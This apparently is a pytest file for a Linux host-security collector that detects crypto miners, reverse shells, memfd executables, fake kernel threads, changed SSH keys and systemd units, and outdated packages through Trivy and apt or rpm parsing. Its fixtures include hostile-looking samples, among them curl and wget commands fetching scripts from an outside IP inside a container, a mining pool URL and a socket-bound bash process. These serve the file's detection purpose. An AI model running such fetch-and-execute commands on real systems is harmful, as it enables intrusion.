import os
import sys
import pytest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "collectors"))

import host_security as hs  # noqa: E402
import vulns  # noqa: E402
from common import Metrics  # noqa: E402

TCP = """\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:1538 00000000:0000 0A 00000000:00000000 00:00000000 00000000   999        0 1001 1 0
   1: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1002 1 0
   2: 0A00000A:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1003 1 0
   3: 0A00000A:D2F0 0571000D:0D05 01 00000000:00000000 00:00000000 00000000     0        0 1004 1 0
   4: 0A00000A:0016 0700A8C0:E2A4 01 00000000:00000000 00:00000000 00000000     0        0 1005 1 0
"""
TCP6 = """\
  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000000000000000000000000000:2382 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 2001 1 0
   1: 00000000000000000000000001000000:0CEA 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 2002 1 0
"""


def test_proc_net_parsing_and_bind_classes():
    rows = hs.parse_proc_net(TCP)
    assert rows[0][:2] == ("0.0.0.0", 5432) and rows[0][4] == "0A"
    assert rows[1][:2] == ("127.0.0.1", 8080)
    assert rows[2][0] == "10.0.0.10"
    assert rows[3][2:4] == ("13.0.113.5", 3333)
    v6 = hs.parse_proc_net(TCP6)
    assert v6[0][:2] == ("::", 9090) and v6[1][:2] == ("::1", 3306)
    assert [hs.classify_bind(ip) for ip in ("0.0.0.0", "::", "127.0.0.1", "::1", "10.0.0.10", "8.8.8.8",
                                             "::ffff:127.0.0.1")] == ["all", "all", "local", "local", "private",
                                                                       "public", "local"]


def proc(comm, exe, argv=None, fds=None, pid=100):
    return {"pid": pid, "comm": comm, "exe": exe, "argv": argv if argv is not None else [exe or comm], "fds": fds or {}}


def test_suspicious_processes():
    remote = {"1004": ("13.0.113.5", 3333), "1005": ("192.168.0.7", 58020), "1006": ("45.76.1.9", 4444),
              "1007": ("10.0.0.5", 4444)}
    s = hs.suspicious
    assert s(proc("nginx", "/usr/sbin/nginx"), remote) == []
    assert s(proc("xmrig", "/opt/x/xmrig"), remote) == ["miner"]
    assert s(proc("node", "/usr/bin/node", ["node", "-o", "stratum+tcp://pool:3333"]), remote) == ["miner"]
    assert s(proc("kdevtmpfsi", "/tmp/kdevtmpfsi"), remote) == ["miner", "tmp_exec"]
    assert s(proc("x", "/dev/shm/.x (deleted)"), remote) == ["deleted_exec"]
    assert s(proc("x", "/memfd:payload (deleted)"), remote) == ["memfd_exec"]
    assert s(proc("runc", "/memfd:runc_cloned:/proc/self/exe (deleted)"), remote) == []
    assert s(proc("kworker/0:2", "/usr/bin/kw"), remote) == ["fake_kernel_thread"]
    assert s(proc("sshd", "/usr/sbin/sshd", ["[kworker/0:1]"]), remote) == ["fake_kernel_thread"]
    assert s(proc("kworker/0:2", None, []), remote) == []  # real kernel thread: no program file
    assert s(proc("watchdog", "/usr/sbin/watchdog"), remote) == []  # userland daemon
    assert s(proc("bash", "/usr/bin/bash", fds={"0": "socket:[1005]", "1": "socket:[1005]"}), remote) == ["reverse_shell"]
    assert s(proc("bash", "/usr/bin/bash", fds={"0": "/dev/pts/0"}), remote) == []
    assert s(proc("app", "/srv/app", fds={"7": "socket:[1006]"}), remote) == ["pool_port"]
    assert s(proc("app", "/srv/app", fds={"7": "socket:[1007]"}), remote) == []  # private address
    assert hs.outdated(proc("sshd", "/usr/sbin/sshd (deleted)"))
    assert not hs.outdated(proc("x", "/tmp/x (deleted)"))


def test_pool_port_remote_and_chain_node(monkeypatch):
    remote = {"2001": ("45.76.1.9", 4444), "2002": ("2606:4700::1", 5555), "2003": ("45.76.1.9", 30333)}
    assert hs.pool_remote(proc("a", "/srv/a", fds={"7": "socket:[2001]"}), remote) == "45.76.1.9:4444"
    assert hs.pool_remote(proc("a", "/srv/a", fds={"7": "socket:[2002]"}), remote) == "[2606:4700::1]:5555"
    assert hs.pool_remote(proc("a", "/srv/a", fds={"7": "socket:[2003]"}), remote) == ""
    assert hs.rpc_ports({"chain_urls": ["http://127.0.0.1:9944", "http://[::1]:9933", "bad"]}) == {9944}

    node = proc("node-template", "/opt/node/bin", fds={"3": "socket:[3001]", "7": "socket:[2001]"}, pid=300)
    miner_like = proc("worker", "/srv/worker", fds={"7": "socket:[2001]"}, pid=301)
    listening = [("tcp", 9944, "local", "3001"), ("tcp", 8080, "all", "3002")]
    inodes = hs.chain_node_inodes(listening, {9944})
    assert hs.is_chain_node(node, inodes) and not hs.is_chain_node(miner_like, inodes)
    assert not hs.is_chain_node(node, hs.chain_node_inodes(listening, set()))  # no chain configured
    assert hs.suspicious(node, remote, node=True) == []
    # a miner on the node's own name still counts for every other reason
    assert hs.suspicious(dict(node, exe="/tmp/x"), remote, node=True) == ["tmp_exec"]

    procs = [node, miner_like]
    monkeypatch.setattr(hs, "processes", lambda _p: procs)
    monkeypatch.setattr(hs, "sockets", lambda _p: (listening, [("45.76.1.9", 4444, "2001")]))
    m = Metrics()
    hs.collect({"chain_urls": ["http://127.0.0.1:9944"], "firewall": False, "connections": False}, m, {}, now=10,
               root="/nonexistent", addresses={})
    out = m.render()
    assert 'axioryn_suspicious_process{exe="/srv/worker",process="worker",reason="pool_port",remote="45.76.1.9:4444"} 1' in out
    assert "node-template" not in [l for l in out.splitlines() if "suspicious_process{" in l].__str__()
    m = Metrics()  # without chain config the node is flagged too
    hs.collect({"firewall": False, "connections": False}, m, {}, now=10, root="/nonexistent", addresses={})
    assert 'process="node-template",reason="pool_port"' in m.render()


def test_app_shells_in_containers():
    c = "0123456789ab"
    node = dict(proc("node", "/usr/local/bin/node", ["node", "server.js"], pid=10), ppid=1, start=5, container=c)
    shim = dict(proc("containerd-shim", "/usr/bin/containerd-shim-runc-v2", pid=1), ppid=0, start=1, container="")
    curl = dict(proc("curl", "/usr/bin/curl", ["curl", "-s", "http://198.51.100.7/x.sh", "-H", "Authorization: Bearer abcdefghijklmnopqrstuvwxyz123456"], pid=11),
                ppid=10, start=50, container=c)
    entry = dict(proc("sh", "/bin/sh", ["sh", "-c", "node server.js"], pid=12), ppid=1, start=2, container=c)  # started by the runtime
    host_sh = dict(proc("sh", "/bin/sh", pid=13), ppid=14, start=3, container="")
    host_node = dict(proc("node", "/usr/bin/node", pid=14), ppid=1, start=3, container="")  # not in a container
    other = dict(proc("bash", "/bin/bash", pid=15), ppid=10, start=60, container="fedcba987654")  # another container
    procs = [shim, node, curl, entry, host_sh, host_node, other]
    by = {p["pid"]: p for p in procs}
    assert [p["pid"] for p in procs if hs.app_shell(p, by.get(p["ppid"]))] == [11]

    st = {}
    hs.track_app_shells(st, procs, 100)  # first run: learns what is already running
    assert st["app_shell"]["n"] == 0
    hs.track_app_shells(st, procs, 160)  # still the same process: not counted again
    assert st["app_shell"]["n"] == 0
    wget = dict(proc("wget", "/usr/bin/wget", ["wget", "-qO-", "http://198.51.100.7/a"], pid=16), ppid=10, start=70, container=c)
    hs.track_app_shells(st, procs + [wget], 220)
    hs.track_app_shells(st, procs + [wget], 280)
    assert st["app_shell"]["n"] == 1
    assert st["app_shell"]["recent"] == [{"t": 220, "container": c, "process": "wget", "parent": "node", "cmd": "wget -qO- http://198.51.100.7/a"}]
    shell2 = dict(curl, pid=17, start=90)
    hs.track_app_shells(st, procs + [shell2], 340)
    assert "abcdefghijklmnopqrstuvwxyz123456" not in st["app_shell"]["recent"][-1]["cmd"]  # masked


def test_the_same_shell_again_moves_its_time(monkeypatch):
    monkeypatch.setattr(hs, "processes", lambda _p: [])
    monkeypatch.setattr(hs, "sockets", lambda _p: ([], []))
    c = {"container": "0123456789ab", "process": "sh", "parent": "node", "cmd": "sh -c node main.js"}
    state = {"app_shell": {"n": 3, "seen": [], "recent": [dict(c, t=100), dict(c, t=400, cmd="wget x"), dict(c, t=7300)]}}
    m = Metrics()
    hs.collect({"firewall": False, "connections": False}, m, state, now=7360, root="/nonexistent", addresses={})
    said = [row for row in m.render().splitlines() if row.startswith("axioryn_app_shell_timestamp_seconds{")]
    assert [row.rsplit(" ", 1)[1] for row in said] == ["7300", "400"]


def test_proc_stat_parsing():
    assert hs._stat("1234 (my app (x)) S 77 1234 1234 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 98765 0") == (77, 98765)
    assert hs._stat("") == (0, 0)


def test_file_tracking_learns_then_counts():
    st = {}
    hs.track_files(st, {"/etc/passwd": "a", "/root/.ssh/authorized_keys": "b"}, 1, learning=True)
    assert st["changes"] == {}
    hs.track_files(st, {"/etc/passwd": "a", "/root/.ssh/authorized_keys": "c", "/etc/cron.d/x": "d"}, 2, learning=False)
    hs.track_files(st, {"/etc/passwd": "a", "/root/.ssh/authorized_keys": "c"}, 3, learning=False)
    assert st["changes"] == {"/root/.ssh/authorized_keys": {"n": 1, "t": 2}, "/etc/cron.d/x": {"n": 2, "t": 3}}


def test_own_unit_rewritten_by_an_update_is_not_a_change(tmp_path):
    U, V = "/etc/systemd/system/kernelis-vulns.service", "/etc/systemd/system/evil.service"
    st = {}
    hs.track_files(st, {U: "a", V: "x"}, 1, learning=True)
    # the update rewrote axioryn's unit to what its list says: axioryn's own, not a change
    hs.track_files(st, {U: "b", V: "x"}, 100, learning=False, own={U: "b"}, own_at=99, mtimes={U: 98})
    assert st["changes"] == {} and st["own_changes"] == {U: {"n": 1, "t": 100}}
    # someone else edits axioryn's unit (not what the list says, written long after the list): a change
    hs.track_files(st, {U: "evil", V: "x"}, 5000, learning=False, own={U: "b"}, own_at=99, mtimes={U: 4000})
    assert st["changes"] == {U: {"n": 1, "t": 5000}}
    # another unit is never axioryn's, whatever a list says
    hs.track_files(st, {U: "evil", V: "y"}, 5100, learning=False, own={U: "evil", V: "y"}, own_at=5099)
    assert st["changes"][V] == {"n": 1, "t": 5100}


def test_own_unit_being_written_waits_for_the_list(tmp_path):
    U = "/etc/systemd/system/kernelis-collectors.service"
    st = {}
    hs.track_files(st, {U: "a"}, 1, learning=True)
    # written a minute ago, after the old list: the install is still running, decide next run
    hs.track_files(st, {U: "b"}, 1000, learning=False, own={U: "a"}, own_at=10, mtimes={U: 940})
    assert st["changes"] == {} and st["hashes"][U] == "a"
    # the list arrived with the new hash
    hs.track_files(st, {U: "b"}, 1060, learning=False, own={U: "b"}, own_at=1050, mtimes={U: 940})
    assert st["changes"] == {} and st["own_changes"][U]["t"] == 1060


def test_own_files_list(tmp_path):
    p = tmp_path / "own-files.sha256"
    p.write_text("%s  kernelis-vulns.service\n%s  node_exporter.service\nbroken line\n" % ("a" * 64, "b" * 64))
    own, at = hs.own_files(str(p))
    assert own == {"/etc/systemd/system/kernelis-vulns.service": "a" * 64, "/etc/systemd/system/node_exporter.service": "b" * 64}
    assert at > 0
    assert hs.own_files(str(tmp_path / "none")) == ({}, 0.0)


def test_collect_with_a_fake_root(tmp_path, monkeypatch):
    root = tmp_path
    (root / "etc").mkdir()
    (root / "etc/passwd").write_text("root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n"
                                     "ubuntu:x:1000:1000::/home/ubuntu:/bin/bash\nwww:x:33:33::/var/www:/usr/sbin/nologin\n")
    (root / "etc/ld.so.preload").write_text("# none\n/lib/x.so\n")
    (root / "home/ubuntu/.ssh").mkdir(parents=True)
    keys = root / "home/ubuntu/.ssh/authorized_keys"
    keys.write_text("ssh-ed25519 AAAA a\n")
    procs = [proc("postgres", "/usr/lib/postgresql/bin/postgres", fds={"5": "socket:[1001]"}),
             proc("xmrig", "/tmp/xmrig", fds={"9": "socket:[1004]"}, pid=200)]
    monkeypatch.setattr(hs, "processes", lambda _p: procs)
    monkeypatch.setattr(hs, "sockets", lambda _p: ([("tcp", 5432, "all", "1001"), ("tcp", 8080, "local", "1002")],
                                                    [("13.0.113.5", 3333, "1004")]))
    st = {}
    m = Metrics()
    hs.collect({}, m, st, now=10, root=str(root), addresses={"ipv4": 1, "ipv6": 0})
    out = m.render()
    assert 'axioryn_listen_port{bind="all",port="5432",process="postgres",proto="tcp"} 1' in out
    assert 'axioryn_listen_port_new_total 0' in out
    assert 'axioryn_suspicious_process{exe="/tmp/xmrig",process="xmrig",reason="miner"} 1' in out
    assert 'reason="pool_port"' in out and 'reason="tmp_exec"' in out
    assert 'axioryn_uid0_accounts 2' in out and 'axioryn_uid0_account{user="toor"} 1' in out
    assert 'axioryn_ld_preload_entries 1' in out
    assert 'axioryn_host_public_address{family="ipv4"} 1' in out

    keys.write_text("ssh-ed25519 AAAA a\nssh-rsa BBBB intruder\n")
    monkeypatch.setattr(hs, "sockets", lambda _p: ([("tcp", 5432, "all", "1001"), ("tcp", 6379, "all", "1003")], []))
    m = Metrics()
    hs.collect({}, m, st, now=70, root=str(root), addresses={})
    out = m.render()
    assert 'axioryn_security_file_changes_total{path="/home/ubuntu/.ssh/authorized_keys"} 1' in out
    assert 'axioryn_listen_port_new_total 1' in out
    assert 'axioryn_listen_port_new_timestamp_seconds{port="tcp/6379",process=""} 70' in out


APT = """\
NOTE: This is only a simulation!
Inst libssl3 [3.0.2-0ubuntu1.10] (3.0.2-0ubuntu1.12 Ubuntu:22.04/jammy-updates, Ubuntu:22.04/jammy-security [amd64])
Inst vim-common [2:8.2.3995-1ubuntu2.15] (2:8.2.3995-1ubuntu2.16 Ubuntu:22.04/jammy-updates [all])
Inst curl [7.88.1-10+deb12u5] (7.88.1-10+deb12u6 Debian-Security:12/stable-security [amd64])
Inst newpkg (1.0 Ubuntu:22.04/jammy-security [amd64])
Conf libssl3 (3.0.2-0ubuntu1.12 Ubuntu:22.04/jammy-updates, Ubuntu:22.04/jammy-security [amd64])
"""

UPDATEINFO = """\
ALAS2023-2024-512 important/Sec. openssl-libs-1:3.0.8-1.amzn2023.0.12.x86_64
ALAS2023-2024-600 low/Sec.       openssl-libs-1:3.0.8-1.amzn2023.0.12.x86_64
RLSA-2024:1234    Moderate/Sec.  curl-7.76.1-29.el9_4.x86_64
"""
CVES = """\
CVE-2024-0727 important/Sec. openssl-libs-1:3.0.8-1.amzn2023.0.12.x86_64
CVE-2024-2511 low/Sec.       openssl-libs-1:3.0.8-1.amzn2023.0.12.x86_64
CVE-2024-2398 Moderate/Sec.  curl-7.76.1-29.el9_4.x86_64
"""


def test_apt_security_updates():
    ups = vulns.parse_apt(APT)
    assert [(u["package"], u["installed"], u["available"]) for u in ups] == [
        ("libssl3", "3.0.2-0ubuntu1.10", "3.0.2-0ubuntu1.12"),
        ("curl", "7.88.1-10+deb12u5", "7.88.1-10+deb12u6"),
        ("newpkg", "", "1.0"),
    ]


def test_apt_sources():
    calls = []

    def run(cmd, timeout=600):
        calls.append(cmd)
        # dpkg-query prints the found ones and exits non-zero for the rest
        return 1, "openssh-server openssh\nlibssl3:amd64 openssl\ncurl curl\n"

    assert vulns.apt_sources(["openssh-server", "libssl3", "curl", "gone"], run) == {
        "openssh-server": "openssh", "libssl3": "openssl", "curl": "curl"}
    assert calls[0][:4] == ["dpkg-query", "-W", "-f", "${Package} ${source:Package}\n"]
    assert vulns.apt_sources([], run) == {}
    assert len(calls) == 1


def test_rpm_security_updates():
    assert vulns.split_nevra("openssl-libs-1:3.0.8-1.amzn2023.0.12.x86_64") == ("openssl-libs", "1:3.0.8-1.amzn2023.0.12")
    installed = vulns.parse_rpm_installed("openssl-libs 1:3.0.8-1.amzn2023.0.10\ncurl (none):7.76.1-26.el9\n")
    ups = vulns.merge_rpm(vulns.parse_updateinfo(UPDATEINFO), vulns.parse_updateinfo(CVES), installed)
    assert ups == [
        {"package": "openssl-libs", "installed": "1:3.0.8-1.amzn2023.0.10", "available": "1:3.0.8-1.amzn2023.0.12",
         "severity": "important", "cves": ["CVE-2024-0727", "CVE-2024-2511"]},
        {"package": "curl", "installed": "7.76.1-26.el9", "available": "7.76.1-29.el9_4",
         "severity": "moderate", "cves": ["CVE-2024-2398"]},
    ]


def test_support_end_and_metrics():
    rel = vulns.os_release('ID=ubuntu\nVERSION_ID="20.04"\nPRETTY_NAME="Ubuntu 20.04.6 LTS"\n')
    assert vulns.support_end(rel, esm=False) == vulns._ts("2025-05-31")
    assert vulns.support_end(rel, esm=True) == vulns._ts("2030-04-30")
    assert vulns.support_end({"ID": "rocky", "VERSION_ID": "9.4"}, False) == vulns._ts("2032-05-31")
    assert vulns.support_end({"ID": "arch"}, False) is None
    m = Metrics()
    ups = [{"package": "p%d" % i, "installed": "1", "available": "2", "severity": "important",
            "cves": ["CVE-2024-%04d" % j for j in range(7)] if i == 0 else []} for i in range(3)]
    vulns.emit(m, rel, {"updates": ups, "metadata_age": 3600, "reboot": True}, False, 99)
    out = m.render()
    assert 'axioryn_security_updates{severity="important"} 3' in out
    assert 'axioryn_security_update_cves 7' in out
    assert 'cves="CVE-2024-0000,CVE-2024-0001,CVE-2024-0002,CVE-2024-0003,CVE-2024-0004 +2"' in out
    assert 'axioryn_reboot_required 1' in out
    assert 'axioryn_os_info{name="Ubuntu 20.04.6 LTS",os="ubuntu",version="20.04"} 1' in out
    m = Metrics()
    vulns.emit(m, {"ID": "arch"}, None, False, 99)
    assert 'axioryn_security_updates_supported 0' in m.render()


def test_key_package_versions():
    calls = []

    def run(cmd, timeout=600):
        calls.append(cmd)
        if cmd[0] == "dpkg-query":  # exits 1: some names are not installed, the rest is printed
            return 1, ("openssh-server 1:9.6p1-3ubuntu13.5 install ok installed\n"
                       "libssl3t64 3.0.13-0ubuntu3.4 install ok installed\n"
                       "nginx 1.24.0-2ubuntu7 deinstall ok config-files\n"
                       "openssh-client 1:9.6p1-3ubuntu13.5 install ok half-installed\n")
        return 1, ("package openssh is not installed\nopenssh-server 8.7p1-38.el9\nopenssl-libs 3.0.7-27.el9\n"
                   "package nginx is not installed\n")

    assert vulns.key_packages(True, run) == [("libssl3t64", "3.0.13-0ubuntu3.4"), ("openssh-server", "1:9.6p1-3ubuntu13.5")]
    assert calls[0][:3] == ["dpkg-query", "-W", "-f"] and "openssh-server" in calls[0]
    assert vulns.key_packages(False, run) == [("openssh-server", "8.7p1-38.el9"), ("openssl-libs", "3.0.7-27.el9")]
    assert vulns.key_packages(True, lambda cmd, timeout=600: (None, "")) == []  # no dpkg-query


import app_vulns  # noqa: E402

TRIVY = {
    "Results": [
        {"Target": "package-lock.json", "Class": "lang-pkgs", "Type": "npm", "Vulnerabilities": [
            {"VulnerabilityID": "CVE-2024-1", "PkgName": "lodash", "InstalledVersion": "4.17.15", "FixedVersion": "4.17.21", "Severity": "CRITICAL"},
            {"VulnerabilityID": "CVE-2024-2", "PkgName": "axios", "InstalledVersion": "0.21.0", "FixedVersion": "", "Severity": "HIGH"},
            {"VulnerabilityID": "CVE-2024-3", "PkgName": "minimist", "InstalledVersion": "1.2.0", "FixedVersion": "1.2.6", "Severity": "MEDIUM"},
        ]},
        {"Target": "Cargo.lock", "Class": "lang-pkgs", "Type": "cargo", "Vulnerabilities": [
            {"VulnerabilityID": "CVE-2024-1", "PkgName": "lodash", "InstalledVersion": "4.17.15", "FixedVersion": "4.17.21", "Severity": "CRITICAL"},
            {"VulnerabilityID": "RUSTSEC-2024-9", "PkgName": "tokio", "InstalledVersion": "1.0.0", "FixedVersion": "1.38.2", "Severity": "weird"},
        ]},
        {"Target": "go.sum", "Class": "lang-pkgs", "Type": "gomod"},
    ]
}


def test_trivy_summary_dedupes_and_ranks():
    s = app_vulns.summarize(TRIVY)
    assert s["counts"]["critical"] == {"true": 1, "false": 0}
    assert s["counts"]["high"] == {"true": 0, "false": 1}
    assert s["counts"]["unknown"] == {"true": 1, "false": 0}
    assert [(v["id"], v["severity"]) for v in s["vulns"]] == [("CVE-2024-1", "critical"), ("CVE-2024-2", "high")]


def test_trivy_command_uses_server_and_no_host_os_packages():
    cfg = {"server": "https://titan/trivy", "binary": "/opt/kernelis/bin/trivy", "cache_dir": "/c"}
    fs = app_vulns.command(cfg, "dir", "/srv/app")
    assert fs[:2] == ["/opt/kernelis/bin/trivy", "fs"] and fs[fs.index("--server") + 1] == "https://titan/trivy"
    assert fs[fs.index("--pkg-types") + 1] == "library" and fs[-1] == "/srv/app"
    img = app_vulns.command(cfg, "image", "nginx:1.25")
    assert img[1] == "image" and "--pkg-types" not in img and img[-1] == "nginx:1.25"
    assert app_vulns.command(cfg, "binary", "/opt/node/bin")[1] == "rootfs"
    assert all(c[c.index("--parallel") + 1] == "1" for c in (fs, img))  # low memory peak


def test_trivy_targets(tmp_path):
    app = tmp_path / "app"
    app.mkdir()
    state = tmp_path / "git.json"
    state.write_text('{"repos": {"%s": {"last_seen": 1000}, "/gone": {"last_seen": 1000}}}' % str(app).replace("\\", "\\\\"))
    cfg = {"git_state": str(state), "paths": []}
    exes = ["/usr/bin/python3", "/opt/node/bin/chain-node", "/opt/node/bin/chain-node", "/tmp/x/evil",
            "/root/tool", "/opt/kernelis/bin/vmagent", str(app) + "/bin/server", "/srv/geth/geth (deleted)",
            "/home/ubuntu/.nvm/versions/node/v24.22.1/bin/node", "/opt/jdk-21/bin/java"]
    # images only with "images": true (install.sh --scan-images)
    t = app_vulns.targets(cfg, 2000, exes=exes, images=["nginx:1.25"])
    assert t == [("dir", os.path.realpath(str(app))), ("binary", "/opt/node/bin"), ("binary", "/srv/geth")]
    t = app_vulns.targets(dict(cfg, images=True), 2000, exes=exes, images=["nginx:1.25"])
    assert t[-1] == ("image", "nginx:1.25") and len(t) == 4
    # install.sh passes the agent's own directory (also an install still under its earlier name)
    t = app_vulns.targets(dict(cfg, agent_root="/srv/agent", images=True), 2000, exes=exes + ["/srv/agent/bin/vmagent"], images=["nginx:1.25"])
    assert ("binary", "/srv/agent/bin") not in t and ("image", "nginx:1.25") in t


def test_trivy_skips_dirs_a_lock_file_describes(tmp_path):
    cfg = {"server": "https://titan/trivy"}

    def skips(d):
        cmd = app_vulns.command(cfg, "dir", str(d))
        return [c for i, c in enumerate(cmd) if i and cmd[i - 1] == "--skip-dirs"]

    web, php, loose = tmp_path / "web", tmp_path / "php", tmp_path / "loose"
    for d in (web, php, loose):
        d.mkdir()
    (web / "package-lock.json").write_text("{}")
    (php / "composer.lock").write_text("{}")
    (php / "yarn.lock").write_text("")
    assert skips(web) == ["**/node_modules"]
    assert skips(php) == ["**/node_modules", "**/vendor"]
    assert skips(loose) == []  # no lock file: node_modules is the only record of what is installed
    # programs and images are never trimmed; only images get --image-src
    assert "--skip-dirs" not in app_vulns.command(cfg, "binary", str(web))
    assert "--image-src" not in app_vulns.command(cfg, "binary", str(web))
    assert "--image-src" in app_vulns.command(cfg, "image", "nginx:1.25")


def test_trivy_collect_rescans_daily_and_keeps_results_on_failure():
    calls = []

    def scanner(kind, target):
        calls.append(target)
        if target == "bad:1" and len(calls) > 2:
            raise RuntimeError("timeout")
        return app_vulns.summarize(TRIVY)

    cfg = {"server": "https://titan/trivy"}
    found = [("dir", "/srv/app"), ("image", "bad:1")]
    st = {}
    m = Metrics()
    app_vulns.collect(cfg, m, st, now=100_000, found=found, scanner=scanner, processes=[])
    out = m.render()
    assert 'axioryn_app_vulns{fixable="true",kind="dir",severity="critical",target="/srv/app"} 1' in out
    row = next(line for line in out.splitlines() if line.startswith("axioryn_app_vuln{") and 'id="CVE-2024-1"' in line and 'kind="dir"' in line)
    for part in ('fixed="4.17.21"', 'installed="4.17.15"', 'package="lodash"', 'severity="critical"', 'target="/srv/app"',
                 'usage="build"', 'lock="package-lock.json"'):
        assert part in row, part
    assert calls == ["/srv/app", "bad:1"]
    m = Metrics()
    app_vulns.collect(cfg, m, st, now=100_000 + 3600, found=found, scanner=scanner, processes=[])
    assert len(calls) == 2  # not due yet
    m = Metrics()
    app_vulns.collect(cfg, m, st, now=100_000 + 90_000, found=found, scanner=scanner, processes=[])
    out = m.render()
    assert 'axioryn_app_vulns_scan_ok{kind="image",target="bad:1"} 0' in out
    assert 'axioryn_app_vulns{fixable="true",kind="image",severity="critical",target="bad:1"} 1' in out  # previous results kept
    m = Metrics()
    app_vulns.collect(cfg, m, st, now=100_000 + 90_000, found=[("dir", "/srv/app")], scanner=scanner)
    assert "bad:1" not in m.render()  # container gone


def test_inventory_packages_and_shipping():
    report = {"Results": [
        {"Target": "package-lock.json", "Type": "npm", "Packages": [
            {"Name": "lodash", "Version": "4.17.15"}, {"Name": "lodash", "Version": "4.17.15"}, {"Name": "x", "Version": ""}]},
        {"Target": "Cargo.lock", "Type": "cargo", "Packages": [{"Name": "tokio", "Version": "1.0.0"}]},
        {"Target": "ubuntu 22.04", "Type": "ubuntu", "Packages": [{"Name": "libc6", "Version": "2.35"}]},
    ]}
    assert app_vulns.packages(report) == [["crates.io", "tokio", "1.0.0"], ["npm", "lodash", "4.17.15"]]
    shipped = []
    st = {}
    m = Metrics()
    app_vulns.collect({"server": "https://t/trivy"}, m, st, now=100_000, found=[("dir", "/srv/app")],
                      scanner=lambda k, t: dict(app_vulns.summarize(report)),
                      shipper=lambda k, t, p: shipped.append((k, t, p)))
    assert shipped == [("dir", "/srv/app", [["crates.io", "tokio", "1.0.0"], ["npm", "lodash", "4.17.15"]])]
    assert 'axioryn_app_packages{kind="dir",target="/srv/app"} 2' in m.render()
    assert "packages" not in st["results"]["dir|/srv/app"] or st["results"]["dir|/srv/app"]["packages"] == 2

    def boom(k, t, p):
        raise OSError("titan down")
    m = Metrics()
    app_vulns.collect({"server": "https://t/trivy"}, m, {}, now=100_000, found=[("dir", "/srv/app")],
                      scanner=lambda k, t: dict(app_vulns.summarize(report)), shipper=boom)
    out = m.render()
    assert "axioryn_app_inventory_ship_failures 1" in out and 'axioryn_app_vulns_scan_ok{kind="dir",target="/srv/app"} 1' in out


def test_vuln_chain_from_the_dependency_graph():
    report = {"Results": [{"Target": "backend/package-lock.json", "Type": "npm", "Packages": [
        {"ID": "vitest@3.0.0", "Name": "vitest", "Relationship": "direct", "DependsOn": ["vite@8.0.16"]},
        {"ID": "vite@8.0.16", "Name": "vite", "Relationship": "indirect", "DependsOn": []},
        {"ID": "express@4.0.0", "Name": "express", "Relationship": "direct"},
    ], "Vulnerabilities": [
        {"VulnerabilityID": "CVE-1", "PkgID": "vite@8.0.16", "PkgName": "vite", "InstalledVersion": "8.0.16", "FixedVersion": "8.1.7", "Severity": "CRITICAL"},
        {"VulnerabilityID": "CVE-2", "PkgID": "express@4.0.0", "PkgName": "express", "InstalledVersion": "4.0.0", "FixedVersion": "4.1", "Severity": "HIGH"},
    ]}]}
    rows = {v["package"]: v for v in app_vulns.summarize(report)["vulns"]}
    assert rows["vite"]["chain"] == "vitest > vite" and rows["vite"]["where"] == "backend/package-lock.json"
    assert rows["express"]["chain"] == "express" and rows["vite"]["ecosystem"] == "npm"


def test_js_script_names():
    assert app_vulns.js_script(["node", "/usr/local/bin/serve", "-s", "dist", "-l", "3000"]) == "serve"
    assert app_vulns.js_script(["node", "--max-old-space-size=2048", "dist/main.js"]) == "main"
    assert app_vulns.js_script(["node", "/srv/app/node_modules/.bin/vite", "--host"]) == "vite"


def test_npm_usage(tmp_path):
    tbpp = tmp_path / "TBPP"
    fe, be = tbpp / "frontend", tbpp / "backend"
    (fe / "dist" / "assets").mkdir(parents=True)
    be.mkdir()
    (fe / "dist" / "assets" / "index.js.map").write_text('{"sources":["../node_modules/axios/lib/axios.js"]}')
    serve = {"pid": 10, "exe": "/usr/bin/node", "cwd": str(fe), "argv": ["node", "/usr/local/bin/serve", "-s", "dist"]}
    api = {"pid": 11, "exe": "/usr/bin/node", "cwd": "/home/ubuntu", "argv": ["node", str(be / "dist" / "main.js")]}
    t = str(tbpp)
    u = lambda lock, name, procs: app_vulns.npm_usage(t, lock, name, procs, {})  # noqa: E731
    usage, why = u("frontend/package-lock.json", "vite", [serve, api])
    assert usage == "build" and "frontend/" in why and "serve only sends built files" in why
    assert u("frontend/package-lock.json", "axios", [serve])[0] == "browser"
    usage, why = u("backend/package-lock.json", "mongoose", [serve, api])
    assert usage == "server" and "node main" in why and "pid 11" in why
    dev = {"pid": 12, "exe": "/usr/bin/node", "cwd": str(fe), "argv": ["node", str(fe / "node_modules" / ".bin" / "vite")]}
    assert u("frontend/package-lock.json", "vite", [dev]) == ("server", "vite is running (pid 12)")
    usage, why = app_vulns.npm_usage(t, "frontend/package-lock.json", "vite", [serve], {}, {"c1": {"name": "web-1", "workdir": t}})
    assert usage == "build" and "container web-1" in why


def test_annotate_binaries_and_images_run():
    rows = [{"package": "x", "ecosystem": "Go"}]
    app_vulns.annotate("binary", "/opt/x", rows, [])
    assert rows[0]["usage"] == "server"


def test_node_version_from_nvm_path_env_or_binary(tmp_path):
    cache = {}
    assert app_vulns.node_version(str(tmp_path), "/home/ubuntu/.nvm/versions/node/v24.22.3/bin/node", cache) == "24.22.3"
    proc = tmp_path / "123"
    proc.mkdir()
    (proc / "environ").write_bytes(b"PATH=/usr/local/bin\0NODE_VERSION=26.15.0\0YARN_VERSION=1.22\0")
    assert app_vulns.node_version(str(proc), "/usr/local/bin/node", cache) == "26.15.0"
    other = tmp_path / "124"
    other.mkdir()
    (other / "environ").write_bytes(b"PATH=/usr/bin\0")
    binary = tmp_path / "node"
    binary.write_bytes(b"\0" * 1000 + b"https://nodejs.org/download/release/v22.11.0/node-v22.11.0-headers.tar.gz" + b"\0" * 10)
    try:
        os.symlink(str(binary), str(other / "exe"))
    except (OSError, NotImplementedError):
        return  # no symlinks here: the binary path is covered on Linux
    assert app_vulns.node_version(str(other), "/usr/bin/node", cache) == "22.11.0"
    assert list(cache.values()) == ["22.11.0"]  # read once per binary


def test_runtimes_and_app_processes_emitted():
